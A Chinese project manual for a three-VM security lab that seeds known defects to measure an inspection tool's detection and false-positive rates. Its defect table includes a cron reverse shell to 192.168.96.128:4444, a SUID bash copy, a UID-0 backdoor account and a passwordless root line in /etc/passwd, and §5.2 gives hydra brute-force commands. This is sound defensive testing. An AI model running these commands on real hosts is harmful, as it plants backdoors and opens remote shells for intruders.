# 靶场搭建与验证手册

> 本文档定义系统的验证环境（靶场）：如何搭建、如何植入缺陷、如何复现攻击、如何计算检出率。
> 对应需求 `docs/requirements.md` 第 2.6 节与验收标准 AC-2。

---

## 0. 为什么必须有靶场

单元测试只能证明"代码按我写的逻辑运行"，不能证明"它真的能发现问题"。这两件事之间存在一个巨大的鸿沟：

```
代码没错  ≠  规则写对了  ≠  规则能在真实日志里命中  ≠  命中后不误报
```

跨越这四层，唯一的办法是造一个**答案已知**的环境。靶场的价值就在"已知答案"四个字——缺陷是我们自己埋的，埋了几个、埋在哪里、证据长什么样，全部记录在案，于是"检出率"才成为一个可以写进验收报告的数字，而不是一句"应该能发现"。

---

## 1. 拓扑与节点

```
                    ┌─────────────────────────────┐
                    │   VMware NAT 192.168.96.0/24 │
                    └─────────────────────────────┘
                              │
        ┌─────────────────────┼─────────────────────┐
        │                     │                     │
┌───────────────┐   ┌─────────────────┐   ┌─────────────────┐
│ Kali 2023.3   │   │ Metasploitable2 │   │ Ubuntu 22.04    │
│ .128          │   │ .129            │   │ .130            │
│ 攻击机 +      │──▶│ 自带漏洞目标    │   │ 人工植入缺陷    │
│ 巡检器运行点  │──▶│                 │   │                 │
└───────────────┘   └─────────────────┘   └─────────────────┘
        │                                         │
        │◀──── rsync 归集日志（pull）─────────────┘
        │◀──── rsync 归集日志（pull）─────────────
        ▼
  /opt/lab/logs/{ubuntu,metasploitable}/   ← 巡检器只读此目录
```

| 编号 | 主机 | IP | 角色 | 说明 |
|---|---|---|---|---|
| 1 | Kali Linux 2023.3 | 192.168.96.128 | 攻击机 + 巡检器 | 发起 nmap/hydra，运行巡检器 |
| 2 | Metasploitable 2 | 192.168.96.129 | 被巡检目标 | 自带 vsftpd 后门、distcc、弱口令等 |
| 3 | Ubuntu 22.04 LTS | 192.168.96.130 | 被巡检目标 | 由 `seed_lab.sh` 人工植入缺陷 |

### 1.1 为什么这样分工

**两类缺陷、两种验证目的。** Metasploitable 2 上的一切问题都是预置的（安装完就已经带着 vsftpd 2.3.4 后门、distcc、bindshell），用来验证"能否发现原本就存在的漏洞"；Ubuntu 上的缺陷是我们主动制造的（改权限、加账号、植后门），用来验证"能否发现由正常状态劣化而来的问题"。后者更接近真实内网场景——绝大多数事故不是装了个漏洞靶机，而是某天有人 `chmod 777` 了一个目录。

**为什么 Ubuntu 是主力被巡检对象。** Metasploitable 2 是 2010 年的系统，日志格式老、服务全是刻意留的洞，不适合作为规则迭代的主战场。Ubuntu 22.04 的 `/var/log/auth.log`、systemd 日志、SSH 配置都与现代生产环境一致，规则在它上面调准了，迁到真实主机才有意义。

---

## 2. 搭建步骤

### 2.1 虚拟网络

1. VMware → 编辑 → 虚拟网络编辑器 → 确认存在 NAT 模式的 `VMnet8`
2. 子网 IP 设为 `192.168.96.0`，子网掩码 `255.255.255.0`
3. **关闭 DHCP 或把范围限制在 `.200-.254`**，然后给三台机手工配置静态 IP

> **为什么不建议用 DHCP**：DHCP 分配的地址会在重启后变化，而日志里记的是 IP。一旦 `.129` 和 `.130` 互换，之前所有基于 IP 的规则断言全部失效，排查起来极痛苦。静态 IP 是这个靶场里回报率最高的一条纪律。

### 2.2 三台机的基础配置

```bash
# 三台机统一：时区与时间（详见 §8 坑 2）
sudo timedatectl set-timezone Asia/Shanghai
sudo timedatectl set-ntp true
```

**Kali（.128）**

```bash
sudo apt update && sudo apt install -y nmap hydra rsync openssh-client
sudo mkdir -p /opt/lab/logs/{ubuntu,metasploitable}
sudo mkdir -p /opt/lab/{baseline,snapshots,reports}
```

**Ubuntu 22.04（.130）**

```bash
sudo apt update
sudo apt install -y rsyslog openssh-server cron
# Ubuntu 最小化安装可能未带 rsyslog，没有它就不会产生 /var/log/auth.log
sudo systemctl enable --now rsyslog

# 建一个只读巡检账号：加入 adm 组即可读 /var/log，不需 sudo
sudo useradd -m -s /bin/bash auditor
sudo usermod -aG adm auditor
sudo passwd auditor          # 设一个密码，记录下来供 rsync 使用
```

**Metasploitable 2（.129）**

```bash
# 默认账号 msfadmin / msfadmin
# 确认 vsftpd 日志开启（否则 §4 的 M-04 无证据可查）
grep xferlog_enable /etc/vsftpd.conf     # 应为 YES
grep xferlog_file   /etc/vsftpd.conf     # 应为 /var/log/vsftpd.log

# Metasploitable 2 无 systemd-timesyncd，需手工校时
sudo ntpdate -u pool.ntp.org || sudo date -s "$(curl -sI http://www.baidu.com | grep -i '^date:')"
```

### 2.3 连通性自检

在 Kali 上执行，三条全通才算搭好：

```bash
ping -c2 192.168.96.129 && ping -c2 192.168.96.130
nmap -p22,80 -sT 192.168.96.129      # 预期 22/80 open
nmap -p22 -sT 192.168.96.130         # 预期 22 open
```

---

## 3. 日志归集：本项目最关键的一个部署决策

巡检器运行在 Kali（.128），但它**不对远端主机做任何远程操作**。日志由 `rsync` 拉取到本地，巡检器只读本地目录。

### 3.1 归集脚本

`scripts/collect.sh`（部署环节，不属于软件功能）：

```bash
#!/usr/bin/env bash
# 从两台目标机拉取日志到 Kali 本地归集目录
set -euo pipefail
DEST=/opt/lab/logs

rsync -az --delete \
  -e "ssh -o StrictHostKeyChecking=no -o ConnectTimeout=10" \
  auditor@192.168.96.130:/var/log/ \
  "$DEST/ubuntu/" \
  --include='auth.log*' --include='syslog*' --include='kern.log*' \
  --include='dpkg.log*' --exclude='*'

rsync -az --delete \
  -e "ssh -o StrictHostKeyChecking=no -o ConnectTimeout=10" \
  msfadmin@192.168.96.129:/var/log/ \
  "$DEST/metasploitable/" \
  --include='auth.log*' --include='vsftpd.log*' --include='samba/**' \
  --exclude='*'
```

> 脚本里的密码用 `~/.ssh/id_rsa` 免密登录解决，**绝不要把密码写进脚本后提交到仓库**——`.gitignore` 已把 `scripts/*.local.sh` 列入排除，但最好的办法还是配免密。

### 3.2 为什么这么设计

| 备选方案 | 为什么不选 |
|---|---|
| 巡检器直接 SSH 到目标机读日志 | 需要内置 SSH 客户端与目标凭据，违背 C-3 单机可部署；且"能远程登录"这件事本身扩大了工具的攻击面 |
| 在目标机装 Agent 上报 | 违背 C-3（不要求常驻服务）；部署成本高，内网现场装不上就演示不了 |
| 挂载共享目录 | 依赖 NFS/SMB 服务，环境要求更高 |
| **rsync 拉取到本地（采用）** | 巡检器只读本地文件，完全满足 C-2 只读约束；归集失败不影响巡检器逻辑；可离线重放 |

这个决策写在 `docs/contract.md` 里，属于**契约级约定**：`Reader` 的实现只面对本地文件系统，不需要任何网络能力。

---

## 4. 缺陷植入清单（24 项）

`scripts/seed_lab.sh` 执行全部植入，并同步写出 `ground_truth.yaml`。

### 4.1 Ubuntu 22.04 人工植入（14 项）

| # | 缺陷 | 植入命令 | 期望规则 ID | 证据位置 |
|---|---|---|---|---|
| U-01 | `/etc/cron.d` 世界可写 | `sudo chmod 777 /etc/cron.d` | `perm_world_writable` | `stat -c '%a %n' /etc/cron.d` |
| U-02 | 可疑 SUID 程序 | `sudo cp /bin/bash /tmp/.bs && sudo chmod 4755 /tmp/.bs` | `suid_unexpected` | `find / -perm -4000 -type f` |
| U-03 | UID=0 的非 root 账号 | `sudo useradd -o -u 0 -g 0 -M backdoor` | `uid_zero_account` | `/etc/passwd:第 N 行` |
| U-04 | 空口令账号 | `sudo useradd -M testuser && sudo passwd -d testuser` | `empty_password` | `/etc/shadow` 第二字段为空 |
| U-05 | sshd 允许 root 密码登录 | `sudo sed -i 's/^#\?PermitRootLogin.*/PermitRootLogin yes/' /etc/ssh/sshd_config` | `ssh_root_login` | `sshd -T \| grep permitrootlogin` |
| U-06 | `/etc/shadow` 权限过宽 | `sudo chmod 644 /etc/shadow` | `perm_sensitive_file` | `stat -c '%a' /etc/shadow`（应为 640） |
| U-07 | cron 反弹 shell 后门 | 写入 `/etc/cron.d/bd`：`* * * * * root bash -i >& /dev/tcp/192.168.96.128/4444 0>&1` | `cron_backdoor` | `/etc/cron.d/bd:1` |
| U-08 | SSH 主机私钥权限过宽 | `sudo chmod 644 /etc/ssh/ssh_host_rsa_key` | `perm_sensitive_file` | `stat -c '%a'`（应为 600） |
| U-09 | 异常监听端口 | `nc -lvnp 4444 &`（需 `apt install netcat-openbsd`） | `unusual_listen_port` | `ss -lntp` |
| U-10 | 新增 systemd 自启服务 | 写 `/etc/systemd/system/sysupdate.service` 并 `systemctl enable` | `persistence_service` | unit 文件 + `systemctl is-enabled` |
| U-11 | PAM 密码复杂度失效 | `sudo sed -i 's/^password.*pam_pwquality/#&/' /etc/pam.d/common-password` | `pam_weak_password` | `common-password:第 N 行` |
| U-12 | 关键文件被篡改 | `echo 'pwned::0:0::/:/bin/bash' \| sudo tee -a /etc/passwd` | `file_integrity` | 哈希与基线不一致 |
| U-13 | SSH 爆破痕迹（失败） | 见 §5.2，hydra 跑 200 次 | `ssh_brute_force` | `auth.log` 内 `Failed password` 序列 |
| U-14 | 爆破后成功登录 | `ssh testuser@192.168.96.130`（U-04 建的空口令账号） | `ssh_brute_force_success` | `auth.log` 内 `Accepted` 紧跟失败序列 |

### 4.2 Metasploitable 2 自带缺陷（10 项）

> 这 10 项**不需要植入**，系统安装完即存在——这正是它的用处：验证巡检器面对"天然有洞的主机"时的检出能力。

| # | 缺陷 | 现状 | 期望规则 ID | 证据位置 |
|---|---|---|---|---|
| M-01 | vsftpd 2.3.4 后门（6200） | 预置 | `backdoor_port_open` | `nmap -p6200` open |
| M-02 | telnet 明文服务（23） | 预置 | `insecure_service` | 端口 23 + `auth.log` |
| M-03 | 弱口令 `msfadmin/msfadmin` | 预置 | `weak_password` | hydra 成功记录 + `auth.log` |
| M-04 | 匿名 FTP 可登录 | 预置 | `anonymous_ftp` | `vsftpd.log` 内 `anonymous` |
| M-05 | distcc 服务（3632） | 预置 | `insecure_service` | 端口 3632 |
| M-06 | bindshell 后门（1524） | 预置 | `backdoor_port_open` | `nc 192.168.96.129 1524` 得 shell |
| M-07 | Samba 弱配置 | 预置 | `samba_weak_config` | `/etc/samba/smb.conf` |
| M-08 | VNC 无口令（5900） | 预置 | `insecure_service` | 端口 5900 |
| M-09 | Web 根目录世界可写 | 预置 | `perm_world_writable` | `stat /var/www` |
| M-10 | rsh/rlogin 信任配置 | 预置 | `insecure_service` | `/etc/hosts.equiv` 含 `+` |

### 4.3 映射关系说明

清单里的"期望规则 ID"是 **契约**：`seed_lab.sh` 植入什么，巡检器就必须报出对应的 `rule_id`。这条链一断，检出率立刻掉下来，从而能精确定位是"没做"还是"做了但规则写错了"。

---

## 5. 攻击操作复现

### 5.1 nmap 端口探测（产生服务暴露证据）

```bash
# 在 Kali 上执行
nmap -sS -p- -T4 192.168.96.129 -oN /opt/lab/reports/nmap_msf.txt
nmap -sV -p22,80 192.168.96.130 -oN /opt/lab/reports/nmap_ubuntu.txt
```

产生的证据：目标机 `/var/log/syslog` 中的连接记录（取决于是否开启 `iptables LOG`，默认无——因此 **M-01~M-09 的证据以实时探测结果为准，不依赖日志**）。这一点要写清楚，否则评委会问"nmap 扫描在日志里到底留了什么"。

### 5.2 hydra 弱口令爆破（产生 auth.log 痕迹）

```bash
# 生成用户名字典
printf "root\nadmin\ntest\ntestuser\nauditor\nmsfadmin\n" > /tmp/users.txt

# 对 Ubuntu 的 SSH 爆破：200 次失败
hydra -L /tmp/users.txt -P /usr/share/wordlists/rockyou.txt \
      -t 4 -e nsr -V 192.168.96.130 ssh \
      2>&1 | head -50 | tee /opt/lab/reports/hydra_ubuntu.txt

# 对 Metasploitable 的 telnet 爆破
hydra -l msfadmin -P /usr/share/wordlists/rockyou.txt \
      -t 4 192.168.96.129 telnet
```

> **注意**：Ubuntu 上若装了 `fail2ban`，爆破会被封号并改变日志形态，测试前先 `sudo systemctl stop fail2ban`。Docker 默认未安装，仅当手动装过需处理。

### 5.3 文件篡改（产生哈希差异）

```bash
# 篡改前先记录基线（这是巡检器的基线来源）
find /etc -type f -name '*.conf' | xargs sha256sum | sort \
  > /opt/lab/baseline/ubuntu_etc_before.txt

# 制造变更
echo "# tampered by lab" | sudo tee -a /etc/ssh/sshd_config
sudo rm /etc/cron.d/bd 2>/dev/null || true       # 制造"删除"类变更

# 巡检后对比
find /etc -type f -name '*.conf' | xargs sha256sum | sort \
  > /opt/lab/baseline/ubuntu_etc_after.txt
diff /opt/lab/baseline/ubuntu_etc_before.txt \
     /opt/lab/baseline/ubuntu_etc_after.txt
```

---

## 6. ground truth 与检出率

### 6.1 ground_truth.yaml 结构

```yaml
- id: U-01
  host: ubuntu
  category: permission
  defect: /etc/cron.d world writable
  expected_rule: perm_world_writable
  evidence: {file: /etc/cron.d, mode: "777"}
  seeded_at: "2026-11-12T10:03:00+08:00"
- id: M-01
  host: metasploitable
  category: service
  defect: vsftpd 2.3.4 backdoor port
  expected_rule: backdoor_port_open
  evidence: {port: 6200, proto: tcp}
```

### 6.2 检出率计算

```
检出率 = 命中的缺陷数 / 植入的缺陷总数
误报率 = 无对应缺陷却报出的告警数 / 总告警数
```

两者必须同时报告。**只报检出率的测试是不完整的**——把规则写成"凡文件就报高危"，检出率 100%，但系统毫无价值。验收标准 AC-2 同时约束了检出率 ≥ 90% 与误报率 ≤ 10%，原因就在这里。

### 6.3 只读约束的可验证方式

C-2 说"对目标系统只读"，这句话必须能被证明，而不能只写在文档里：

```bash
# 巡检前，对目标机全盘关键目录做哈希快照
ssh auditor@192.168.96.130 'find /etc /usr/bin /usr/sbin -type f -printf "%p %s %T@\n" | sort | sha256sum' \
  > /opt/lab/reports/ro_before.txt

# 跑一轮完整巡检
inspect run --once --config /opt/lab/config/lab.yaml

# 巡检后再算一次，两次必须完全一致
ssh auditor@192.168.96.130 'find /etc /usr/bin /usr/sbin -type f -printf "%p %s %T@\n" | sort | sha256sum' \
  > /opt/lab/reports/ro_after.txt

diff /opt/lab/reports/ro_before.txt /opt/lab/reports/ro_after.txt && echo "只读约束通过"
```

这个验证要放进 M7 的测试报告，答辩时可以直接展示。

---

## 7. 日志源对照表

| 主机 | 服务 | 日志路径 | 格式 | 关键字段 |
|---|---|---|---|---|
| Ubuntu .130 | SSH | `/var/log/auth.log` | syslog | `Failed password` / `Accepted` / 源 IP / 用户名 |
| Ubuntu .130 | 系统 | `/var/log/syslog` | syslog | cron 执行、服务启停 |
| Ubuntu .130 | 内核 | `/var/log/kern.log` | syslog | 模块加载 |
| Ubuntu .130 | 包管理 | `/var/log/dpkg.log` | 自定义 | 安装记录（用于白名单豁免） |
| Metasploitable .129 | telnet/ssh | `/var/log/auth.log` | syslog | `login` / `Failed` |
| Metasploitable .129 | FTP | `/var/log/vsftpd.log` | xferlog | `OK LOGIN` / `anonymous` |
| Metasploitable .129 | Samba | `/var/log/samba/` | 自定义 | 连接与认证 |
| Kali .128 | 全部 | `/var/log/auth.log` 等 | syslog | 攻击侧痕迹（可选对照） |

> 首次搭建完成后，**必须实测确认以上路径真实存在且有内容**，特别是 `vsftpd.log`（受 `xferlog_enable` 控制）与 Ubuntu 的 `auth.log`（受 `rsyslog` 是否安装影响）。B 在 M1 的《日志源与格式调研表》里要给出实测结果，不能照抄本表。

---

## 8. 十个必踩的坑

| # | 坑 | 表现 | 处理 |
|---|---|---|---|
| 1 | VMware NAT 网段与描述不符 | 三台机 ping 不通或 IP 不是 `.128-.130` | 虚拟网络编辑器里改子网到 `192.168.96.0/24`，关 DHCP 用静态 IP |
| 2 | **Metasploitable 2 时钟漂移** | 挂起恢复后时间偏几小时，日志时间戳与实测对不上 | 开机后手动校时；反过来这也是**时间归一化的最佳测试用例**，别急着修 |
| 3 | Ubuntu 未装 rsyslog | 没有 `/var/log/auth.log`，所有日志规则全部失效 | `apt install rsyslog && systemctl enable --now rsyslog` |
| 4 | vsftpd 未开 xferlog | `vsftpd.log` 为空，M-04 无证据 | 检查 `/etc/vsftpd.conf` 的 `xferlog_enable=YES` |
| 5 | 时区不一致 | 跨机关联时间对不上，归一到 UTC 后仍偏移 | 三台机统一 `Asia/Shanghai`；归一化逻辑要处理带时区与不带时区两种格式 |
| 6 | logrotate 半夜自动轮转 | 测试时日志突然变小，增量读取逻辑报错 | 用 `logrotate -f /etc/logrotate.d/rsyslog` 手动触发；这本身是必须测的场景 |
| 7 | fail2ban 干扰爆破测试 | 中途 IP 被封，hydra 拿不到 200 次失败 | 测试前停服务 |
| 8 | 弱口令账号被 sudo 拒绝 | U-03 的 `-o -u 0` 账号登不进 | 只为验证 `/etc/passwd` 静态分析，不需要真能登录 |
| 9 | 虚拟机克隆导致 IP 冲突 | 两机同 IP，网络时通时断 | 克隆后立刻改 `/etc/netplan/*.yaml` 与 `/etc/hosts` |
| 10 | 巡检账号权限不足 | 大量"未能读取"，检出率虚假下降 | 加入 `adm` 组（可读 `/var/log`），在 M1 的权限矩阵里写清 |

---

## 9. 与其他里程碑的衔接

| 里程碑 | 靶场相关产出 |
|---|---|
| M1 | 本文档定稿；B 实测日志源，填《日志源与格式调研表》 |
| M2 | 用真实 `auth.log` 验证读取模块；配置用 `config/lab.yaml` |
| M3 | `seed_lab.sh` v1（U-01~U-12），建立基线 |
| M4 | 对两台目标机并发巡检；日志归集自动化 |
| M5 | 缺陷全景快照 + 回放验证 |
| M6 | 等保映射在真实发现上的合规矩阵 |
| M7 | 全量 24 项检出率与误报率报告；只读约束验证 |
| M8 | 靶场作为演示环境，附一键重建脚本 |

---

## 10. 单机目录型靶场（12-20 落地，已实测）

真机三节点靶场（§1~§4）需要虚拟机；日常回归与 AC-2/AC-3 的**可复现取数**先用一套目录型靶场：

- **`scripts/seed_lab.sh --root <dir>`**：在任意目录里种下当前 12 条内置规则能判的 12 个缺陷
  （权限、SUID、UID 0 账号、空口令、sshd 弱配置、反弹 shell 定时任务、基线篡改、
  ssh 爆破 / root 登录、Web 扫描 / 注入 / 登录爆破），同时生成 `config.yaml` 与 `ground_truth.yaml`。
  不碰 `/etc`、不需要 root；`--phase tamper` 在 `baseline accept` 之后制造完整性变更。
- **`scripts/eval_lab.py --db <inspect.db> --truth <ground_truth.yaml>`**：从状态库最近一轮快照
  取告警，按 `expected_rule + match` 对 ground truth 算检出率与误报率，默认按 AC-2 ≥90%、
  AC-3 ≤10% 给退出码（`--json` 出机读结果）。
- **实测（12-20，WSL Ubuntu 24.04，`baseline accept` → `tamper` → `inspect run`）**：
  检出率 **12/12 = 100%**、误报率 **0/13 = 0%**，`eval_lab.py` 判定 PASS。
- **范围**：只覆盖"现行规则能判、且不需要真实网络服务"的 12 项；Metasploitable 的服务类缺陷
  （后门端口、弱口令、匿名 FTP 等）与 §4.1 中没有对应规则的项（如 SSH 私钥 644、监听端口）**不在内**，
  需要 §1 的三节点靶场补测。`world_writable_sensitive` / `suid_unexpected` 依赖 POSIX 权限位，
  必须在 Linux / WSL 上跑。
- **顺带发现一处盲区**：`FileReader.glob()` 用标准 `glob`，`目录/*` 不枚举隐藏文件——
  SUID 载荷若命名为 `/tmp/.bs`（§4.1 U-02 原样）会被漏掉；目录型靶场因此用非隐藏名 `bs_payload`。
  是否改为同时枚举 `.*` 留给规则/读取层评估。
